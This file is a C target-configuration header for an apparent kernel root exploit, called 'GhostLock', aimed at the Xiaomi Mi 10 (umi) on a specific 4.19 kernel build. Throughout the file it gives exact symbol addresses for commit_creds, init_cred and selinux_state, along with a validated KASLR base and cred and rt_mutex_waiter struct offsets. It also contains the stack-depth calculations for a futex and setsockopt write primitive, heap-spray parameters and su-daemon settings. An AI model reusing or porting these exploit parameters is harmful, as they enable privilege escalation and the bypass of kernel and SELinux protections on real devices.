/* GhostLock-umi — Target Header (小米10 / umi / SM8250)
 * Kernel: 4.19.157-perf-g8e1dce01cadc  (OS1.0.7.0.TJBCNXM, built 2025-11-01)
 *
 * 约定 (CONVENTION):
 *   SYM_* 一律为「静态 vaddr」(不含 KASLR slide)，与 KIMAGE_TEXT_BASE 同基址。
 *   gl12.c 用  OFF_X = SYM_X - KIMAGE_TEXT_BASE  得到 slide 无关的镜像内偏移，
 *   运行时地址 = 泄漏的 g_text + OFF_X。
 *
 * 来源 (GROUND TRUTH):
 *   E:\Projects\Mi10Root\work\rom_os107\symbols.txt — 从设备当前固件
 *   (OS1.0.7.0.TJBCNXM, proc_version 与符号表 version string 完全一致)
 *   boot.img 解出的 kallsyms。与 Mi10Root/work/umi/gl_umi.c (旧端口, seldel
 *   阶段实测验证过) 的偏移逐一吻合。
 *   thyme (小米10S) 的 kallsyms 仅作参考 —— 构建不同, 偏移不同。
 */

#ifndef TARGET_UMI_H
#define TARGET_UMI_H

/* ============================================================
 * KASLR & 基址
 * ============================================================ */

/* _text 的静态虚拟地址 (kallsyms)
 * SM8250 (骁龙865) 4.19 内核: VA_BITS=39
 * 2026-12-06 USB 设备实测: slide=0x15f9600000, text=0xffffff9601680000
 *   0xffffff9601680000 - 0x15f9600000 = 0xffffff8008080000  ✓
 */
#define KIMAGE_TEXT_BASE    0xffffff8008080000ULL

/* kernel_phys_load: SM8250 (骁龙865) */
#define KERNEL_PHYS_LOAD    0x80000000ULL

/* ============================================================
 * 关键符号 — umi 静态 vaddr (OS1.0.7.0 symbols.txt)
 * ============================================================ */

/* --- KASLR 泄漏 / 调度器采样锚点 --- */
#define SYM___SCHEDULE              0xffffff80095f1af0ULL  /* OFF 0x1571af0 */
#define SYM___SCHED_SETSCHEDULER    0xffffff8008101b30ULL  /* OFF 0x81b30   */
#define LEN_SCHED_SETSCHEDULER      0xaa0                  /* 旧端口实测函数长度 */

/* --- 写原语 --- */
#define SYM_RB_ERASE_CACHED         0xffffff80095e66a0ULL  /* OFF 0x15666a0 */

/* --- Root 目标 --- */
#define SYM_INIT_CRED               0xffffff800b22bca8ULL  /* OFF 0x31abca8 */
#define SYM_INIT_TASK               0xffffff800b21bf40ULL  /* OFF 0x319bf40 */
#define SYM_COMMIT_CREDS            0xffffff80080ee288ULL  /* OFF 0x6e288   */

/* --- SELinux --- */
#define SYM_SELINUX_STATE           0xffffff800bfbd000ULL  /* OFF 0x3f3d000 */

/* --- 验证靶子 --- */
#define SYM_SYSCTL_PERF_EVENT_PARANOID  0xffffff800b20e22cULL  /* OFF 0x318e22c */
/* 旧端口 scratch: perf_paranoid 之后的空洞 VA (零写测试靶) */
#define SYM_RND_VA_SPACE            0xffffff800b20e340ULL  /* OFF 0x318e340 */

/* --- 栈/内存 --- */
#define SYM_INIT_STACK              0xffffff800b200000ULL  /* OFF 0x3180000 */

/* --- KSU late-load --- */
#define SYM_KALLSYMS_LOOKUP_NAME    0xffffff80081a35e0ULL  /* OFF 0x1235e0  */

/* --- UMH 路径 (C ashmem) --- */
/* 4.19 有 /dev/ashmem, misc 号 56 */
#define ASHMEM_MISC_DEVNUM          56

/* --- workqueue 符号 (UMH 路径备用) --- */
#define SYM_SYSTEM_UNBOUND_WQ       0xffffff800b20db80ULL  /* OFF 0x318db80 */

/* ============================================================
 * 结构体偏移 (4.19 内核, 旧端口 umi 反汇编验证)
 * ============================================================ */

/* task_struct */
#define TASK_CRED                   0x7e8   /* current->cred */
#define TASK_REAL_CRED              0x7e0   /* current->real_cred */
#define TASK_PI_WAITERS_RB          0x8c0   /* current->pi_waiters.rb_root.rb_node */
#define TASK_PI_BLOCKED_ON          0x8d8   /* current->pi_blocked_on */
#define TASK_PRIO                   0x6c    /* current->prio */

/* struct cred (sizeof=168) */
#define CRED_UID                    0x04
#define CRED_GID                    0x08
#define CRED_EUID                   0x14    /* 20 */
#define CRED_EGID                   0x18    /* 24 */
#define CRED_SECURITY               0x78    /* 120 */
#define CRED_SIZE                   0xa8    /* 168 */

/* struct rt_mutex_waiter (compact, 4.19 layout) */
#define W_PC                        0x00    /* tree_entry.__rb_parent_color */
#define W_RIGHT                     0x08    /* tree_entry.rb_right          */
#define W_LEFT                      0x10    /* tree_entry.rb_left           */
#define W_TASK                      0x30    /* waiter->task */
#define W_LOCK                      0x38    /* waiter->lock */
#define W_PRIO                      0x40    /* waiter->prio */
#define W_DLINE                     0x48    /* waiter->deadline */
#define W_SIZE                      0x50    /* sizeof(rt_mutex_waiter) compact */

/* pipe_inode_info (4.19 legacy 16-slot) — UMH 路径备用 */
#define PIPE_BUF_OFFSET             0x40
#define PIPE_MAX_USAGE              0xc8
#define PIPE_RING_SIZE              0xcc

/* struct file_operations (4.19) — UMH 路径备用 */
#define FOPS_READ                   0x20
#define FOPS_WRITE                  0x28
#define FOPS_OWNER                  0x78

/* miscdevice */
#define MISCDEV_FOPS                0x10

/* SELinux (4.19: no selinux_blob_sizes, direct cred->security) */
#define SELINUX_CRED_BLOB_OFF       0

/* ---- stack geometry (setsockopt MCAST_BLOCK_SOURCE) ----
 * umi measured values (from OS1.0.7.0 vmlinux disassembly; differs from thyme —
 * umi's pt_regs is larger, do_ip_setsockopt frame is deeper):
 *   syscall entry: pt_regs 0x140 (finish_ret_to_user: add sp, sp, #0x140)
 *   + el0_svc_handler 0x10 + el0_svc_common 0x40
 *   futex path: __arm64_sys_futex 0x70; do_futex stp x29,x30,[sp,#-0x60]!
 *     -> rt_waiter = x29 - 0xc8  ->  depth 0x328
 *   setsockopt path: do_ip_setsockopt frame 0x190, copy dst sp+0x20
 *     -> depth 0x140+0x10+0x40+0x50+0x10+0x10+0x30+0x190-0x20 = 0x3a0
 *   STAMP_OFF(f) = 0x3a0 - 0x328 + f = 0x78 + f
 *
 * NOTE: gl_umi's comment says sock_common_setsockopt (frame 0x10), but the
 * actual call chain is sock_setsockopt (frame 0x80).  The 0x70 difference
 * would give STAMP_DEPTH=0x410, but gl_umi's empirically-measured 0x3a0 worked.
 * The discrepancy suggests the actual frame layout differs from the static
 * disassembly (possibly compiler optimization or a different code path).
 * We use gl_umi's proven values.
 */
#define WAITER_DEPTH                0x328
#define STAMP_DEPTH                 0x3a0
#define STAMP_OFF(f)                (STAMP_DEPTH - WAITER_DEPTH + (f))

#define PSELECT_WAITER_SHIFT        0
#define MAX_FEASIBLE_WORD           7

/* ============================================================
 * KernelSnitch 参数
 * ============================================================ */
#define KMS_SPRAY_COUNT             512
#define KMS_SLAB_DRAIN_COUNT        256

/* ============================================================
 * 栈写入方法 (setsockopt, 参考 thyme gl12.c)
 * ============================================================ */
#define MCAST_BLOCK_SOURCE          43
#define T2_TIMEOUT_MS               1500
#define CL_TIMEOUT_MS               200

/* ============================================================
 * UMH Root (Path A) — 备用
 * ============================================================ */
#define USE_UMH_PATH                1

/* ============================================================
 * su_daemon 参数
 * ============================================================ */
#define SU_SOCKET_PATH              "/data/local/tmp/temp_su.sock"
#define SU_DEFAULT_UIDS             "1000,2000"

/* ============================================================
 * 日志与调试
 * ============================================================ */
#define LOG_PATH                    "/data/local/tmp/gl12.log"
#define OUT_PATH                    "/data/local/tmp/gl12.out"

#endif /* TARGET_UMI_H */